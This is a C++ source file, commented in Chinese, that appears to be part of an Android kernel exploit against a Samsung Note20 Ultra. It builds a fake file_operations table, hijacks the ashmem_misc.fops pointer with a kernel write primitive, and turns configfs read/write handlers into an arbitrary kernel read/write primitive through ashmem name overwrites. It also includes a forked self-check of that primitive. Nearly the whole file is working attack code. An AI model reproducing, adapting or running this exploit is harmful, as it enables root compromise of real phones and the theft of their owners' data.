#include <cstring>
#include <cstdlib>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include "tools.h"
#include "const.h"
#include "prim/prim.h"

// GhostLock ashmem_misc.fops 单指针劫持 + configfs ARW（k40 风格，Note20U 版）
//
// 与 misc_list 载体不同：不往 misc_list 里插假节点，而是直接写 ashmem_misc.fops 指针。
// open /dev/ashmem 走的是**未改动的 misc_list**（找到真 ashmem），随后 file->f_op 被替换成
// 我们放在 SKB 直映射页里的假 fops。避开了 misc_list 遍历的 panic 路径。
//
// Samsung 4.19 差异：ashmem name 有 12 字节前缀 "dev/ashmem/"（ASHMEM_NAME_PREFIX_LEN=12），
// configfs_buffer 覆写在 name 上，所以字段偏移要减 12。

// 假 fops 在 payload 页内的偏移
#define CARRIER_FOPS_OFF 0x1000
#define CARRIER_SCRATCH_OFF 0x2000

#define ASHMEM_NAME_LEN 256
#define ASHMEM_NAME_PREFIX_LEN 11
#define ASHMEM_PREFIX_COUNT 0x6d6873612f766564ULL

static void put64(unsigned char *p, size_t off, unsigned long v) {
  memcpy(p + off, &v, 8);
}
static void put32(unsigned char *p, size_t off, uint32_t v) {
  memcpy(p + off, &v, 4);
}
static inline unsigned long slid(unsigned long link) { return link + kaslr_slide; }

// 在 payload 页内构建假 fops（file_operations，~0xE0 字节）
void carrier_build_skb(unsigned char *p, unsigned long payload_base) {
  (void)payload_base;
  memset(p + CARRIER_FOPS_OFF, 0, 0x100);
  // configfs_read_file / configfs_write_bin_file 是 legacy .read/.write 签名
  // （反汇编确认读 x0+0x108=file->private_data）；__vfs_read/__vfs_write 先查
  // read(0x10)/write(0x18) 再查 read_iter/write_iter，故必须放 read/write 槽。
  // 函数指针必须是原始 .text VA（.text slide=0），不能加 PAD_OFFSET（slid 是直映射别名，
  // 内核按 VA 调用函数）。
  put64(p, CARRIER_FOPS_OFF + FOPS_OWNER_OFF, 0);
  put64(p, CARRIER_FOPS_OFF + FOPS_LLSEEK_OFF, 0);
  put64(p, CARRIER_FOPS_OFF + FOPS_READ_OFF, LINK_CONFIGFS_READ);
  put64(p, CARRIER_FOPS_OFF + FOPS_WRITE_OFF, LINK_CONFIGFS_WRITE);
  put64(p, CARRIER_FOPS_OFF + FOPS_READ_ITER_OFF, 0);
  put64(p, CARRIER_FOPS_OFF + FOPS_WRITE_ITER_OFF, 0);
  put64(p, CARRIER_FOPS_OFF + FOPS_IOCTL_OFF, LINK_ASHMEM_IOCTL);
  put64(p, CARRIER_FOPS_OFF + FOPS_COMPAT_IOCTL_OFF, LINK_ASHMEM_COMPAT_IOCTL);
  put64(p, CARRIER_FOPS_OFF + FOPS_MMAP_OFF, LINK_ASHMEM_MMAP);
  put64(p, CARRIER_FOPS_OFF + FOPS_OPEN_OFF, getenv("NOOPEN") ? 0 : LINK_ASHMEM_OPEN);
  put64(p, CARRIER_FOPS_OFF + FOPS_RELEASE_OFF, LINK_ASHMEM_RELEASE);
  put64(p, CARRIER_FOPS_OFF + FOPS_SPLICE_READ_OFF, LINK_GENERIC_SPLICE);
  put64(p, CARRIER_FOPS_OFF + FOPS_SHOW_FDINFO_OFF, LINK_ASHMEM_SHOW_FDINFO);
}

// 受限写一次：*ashmem_misc.fops = fake_fops。layout=1 寄生写会落在 fake_fops+8（llseek 槽），
// 但 open/read/write/ioctl 都不走 llseek，可接受。
static int carrier_install_fops(unsigned long payload_base) {
  unsigned long fake_fops = payload_base + CARRIER_FOPS_OFF;
  if (getenv("FOPSTEST")) {
    // 诊断：劫持到真实 ashmem_fops（已知合法地址），看 open 是否还 panic。
    // 若不 panic -> 写原语+fops 劫持都正常，问题在 SKB 回收（fake fops 错位）。
    Prim::getInstance().write_link_direct(LINK_ASHMEM_MISC_FOPS, LINK_ASHMEM_FOPS, 1);
    return 0;
  }
  Prim::getInstance().write_link_direct(LINK_ASHMEM_MISC_FOPS, fake_fops, 1);
  return 0;
}

// ---- ashmem name 覆写（处理 0 字节：name 是 null 结尾字符串，不能含 0） ----
static int put_blob_no_zeros(int fd, const unsigned char *blob, size_t len) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));
  for (size_t i = 0; i < len; i++) name[i] = blob[i] ? blob[i] : 1;
  name[len] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}
static int put_blob_zero_at(int fd, const unsigned char *blob, size_t pos) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));
  for (size_t i = 0; i < pos; i++) name[i] = blob[i] ? blob[i] : 1;
  name[pos] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}
static int set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
  int r0 = put_blob_no_zeros(fd, blob, len);
  if (r0 != 0) { char b[64]; snprintf(b, sizeof(b), "[carrier] put_blob_no_zeros ret=%d errno=%d\n", r0, errno); pstr(b); fsync(2); return -1; }
  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] == 0) {
      int r = put_blob_zero_at(fd, blob, i - 1);
      if (r != 0) { char b[64]; snprintf(b, sizeof(b), "[carrier] put_blob_zero_at i=%zu ret=%d errno=%d\n", i - 1, r, errno); pstr(b); fsync(2); return -1; }
    }
  }
  return 0;
}

// configfs ARW：写 target 处 len 字节
static ssize_t configfs_write_once(int fd, unsigned long target, const void *data, size_t len) {
  unsigned char blob[128];
  const uintptr_t write_align = 0x01000000ULL;
  const uint32_t max_write_window = 0x02000000U;
  if (!data || !len) { errno = EINVAL; return -1; }
  uintptr_t base = target & ~(write_align - 1);
  off_t pos = (off_t)(target - base);
  uintptr_t end = (uintptr_t)pos + len;
  uint32_t buffer_size = 0;
  if (end > max_write_window) { errno = ERANGE; return -1; }
  // buffer_size 的低 3 字节不能含 0（ashmem name 不能含 NUL）
  for (uintptr_t candidate_size = end;
       candidate_size <= max_write_window && candidate_size - end < 0x200;
       candidate_size++) {
    int usable = 1;
    for (size_t i = 0; i < 3; i++) {
      if (!((candidate_size >> (i * 8)) & 0xff)) { usable = 0; break; }
    }
    if (usable) { buffer_size = (uint32_t)candidate_size; break; }
  }
  if (!buffer_size) { errno = ERANGE; return -1; }
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, base);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, buffer_size);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  if (set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pwrite(fd, data, len, pos);
}
// configfs ARW：读 target 处 len 字节
static ssize_t configfs_read_once(int fd, unsigned long target, void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t page = 0;
  off_t pos = 0;
  if (!data || !len) { errno = EINVAL; return -1; }
  memset(blob, 0, sizeof(blob));
  memset(blob, 1, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN);
  for (uint64_t window = len; window < len + 0x10000; ++window) {
    uintptr_t candidate_pos = ASHMEM_PREFIX_COUNT - window;
    if (target < candidate_pos) continue;
    uintptr_t candidate_page = target - candidate_pos;
    int usable = 1;
    for (size_t i = 0; i < sizeof(candidate_page); ++i) {
      if (!((candidate_page >> (i * 8)) & 0xff)) { usable = 0; break; }
    }
    if (usable) { page = candidate_page; pos = (off_t)candidate_pos; break; }
  }
  if (!page) { errno = ERANGE; return -1; }
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, page);
  put32(blob, CFG_NEEDS_READ_FILL_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  if (set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pread(fd, data, len, pos);
}

// 找一个 shell 能打开的 ashmem 设备节点（SELinux：/dev/ashmem 是 ashmem_device，shell 打不开；
// /dev/ashmem<uuid> 是 ashmem_libcutils_device，shell 可打开）。
#include <dirent.h>
static int open_ashmem(void) {
  int fd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
  if (fd >= 0) return fd;

  DIR *d = opendir("/dev");
  if (d) {
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
      if (strncmp(de->d_name, "ashmem", 6) != 0) continue;
      if (strcmp(de->d_name, "ashmem") == 0) continue;
      char path[256];
      snprintf(path, sizeof(path), "/dev/%s", de->d_name);
      fd = open(path, O_RDWR | O_CLOEXEC);
      if (fd >= 0) { closedir(d); return fd; }
    }
    closedir(d);
  }
  return -1;
}

// 自校验：open ashmem 命中假 fops，然后 configfs 写/读 scratch 验证 ARW。
static int carrier_selfcheck(unsigned long payload_base) {
  char buf[160];
  unsigned long scratch = payload_base + CARRIER_SCRATCH_OFF;
  int readonly = getenv("CARRIER_READONLY") != NULL;

  snprintf(buf, sizeof(buf), "[carrier] selfcheck begin\n");
  pstr(buf); fsync(2);

  int fd = open_ashmem();
  snprintf(buf, sizeof(buf), "[carrier] open ashmem fd=%d errno=%d\n", fd, errno);
  pstr(buf); fsync(2);
  if (fd < 0) return -1;

  const char payload[] = "CONFIGFS_ARW_OK";
  ssize_t wn = -1;
  if (!readonly) {
    wn = configfs_write_once(fd, scratch, payload, sizeof(payload));
    snprintf(buf, sizeof(buf), "[carrier] configfs write n=%lld errno=%d\n", (long long)wn, errno);
    pstr(buf); fsync(2);
  } else {
    pstr("[carrier] READONLY: skip configfs write\n"); fsync(2);
  }

  char rb[sizeof(payload)];
  memset(rb, 0, sizeof(rb));
  ssize_t rn = configfs_read_once(fd, scratch, rb, sizeof(rb));
  snprintf(buf, sizeof(buf), "[carrier] configfs read n=%lld errno=%d match=%d\n",
           (long long)rn, errno, (rn == (ssize_t)sizeof(rb) && memcmp(rb, payload, sizeof(payload)) == 0));
  pstr(buf); fsync(2);

  close(fd);
  if (readonly) return rn == (ssize_t)sizeof(rb) ? 0 : -1;
  return (wn == (ssize_t)sizeof(payload) && rn == (ssize_t)sizeof(rb) &&
          memcmp(rb, payload, sizeof(payload)) == 0) ? 0 : -1;
}

// 回收后按 fake_fops 签名扫描 order 对齐候选，定位 discard 合并后的真实 frag。
// 签名扫的是 fake_fops 数据页（owner==0 && read==configfs_read），寄生写只落 llseek 槽（无害）。
#define CARRIER_MM_ORDER 3
#define CARRIER_SKB_DATA_DELTA (-3712LL)
static unsigned long carrier_find_frag(unsigned long base) {
  unsigned long sig_read = slid(LINK_CONFIGFS_READ);
  for (int N = CARRIER_MM_ORDER; N <= 10; N++) {
    unsigned long frag = base & ~((1UL << (N + 12)) - 1);
    std::vector<unsigned long> d0, d2;
    Prim::getInstance().read_link_direct(frag + 0x180, d0, 1, 1);  // owner
    Prim::getInstance().read_link_direct(frag + 0x190, d2, 1, 1);  // read
    char b[160];
    snprintf(b, sizeof(b), "[carrier] find N=%d frag=0x%lx owner=0x%lx read=0x%lx sig=0x%lx\n",
             N, frag, d0.size()?d0[0]:0, d2.size()?d2[0]:0, sig_read);
    pstr(b); fsync(2);
    if (d0.size() && d2.size() && d0[0] == 0 && d2[0] == sig_read) return frag;
  }
  return 0;
}

// 载体入口：spray -> fork（父进程写原语并停车，子进程 open+ARW 自校验）。
int carrier_run() {
  Print print("carrier");
  unsigned long base = carrier_spray_page();
  if (!base) {
    print("carrier blocked: spray page unavailable");
    return -1;
  }
  print("base=", base);
  // minimal-repro 不扫描：直接假设 SKB frag 落到 base（回收序列保证）。
  // carrier_find_frag 读回收页会因读原语寄生写 panic，故跳过扫描。
  unsigned long frag = base;
  unsigned long payload_base = frag + CARRIER_SKB_DATA_DELTA;
  print("frag=", frag, " payload_base=", payload_base);

  if (getenv("NOCHILD")) {
    carrier_install_fops(payload_base);
    for (;;) pause();
    return 0;
  }

  pid_t pid = fork();
  if (pid < 0) {
    print("fork failed errno=", errno);
    return -1;
  }
  if (pid == 0) {
    pstr("[carrier] child forked\n"); fsync(2);
    usleep(3000000);
    pstr("[carrier] child after usleep\n"); fsync(2);
    int rc = carrier_selfcheck(payload_base);
    char b[64];
    snprintf(b, sizeof(b), "[carrier] child selfcheck rc=%d\n", rc);
    pstr(b); fsync(2);
    _exit(rc);
  }

  carrier_install_fops(payload_base);
  for (;;) pause();
  return 0;
}
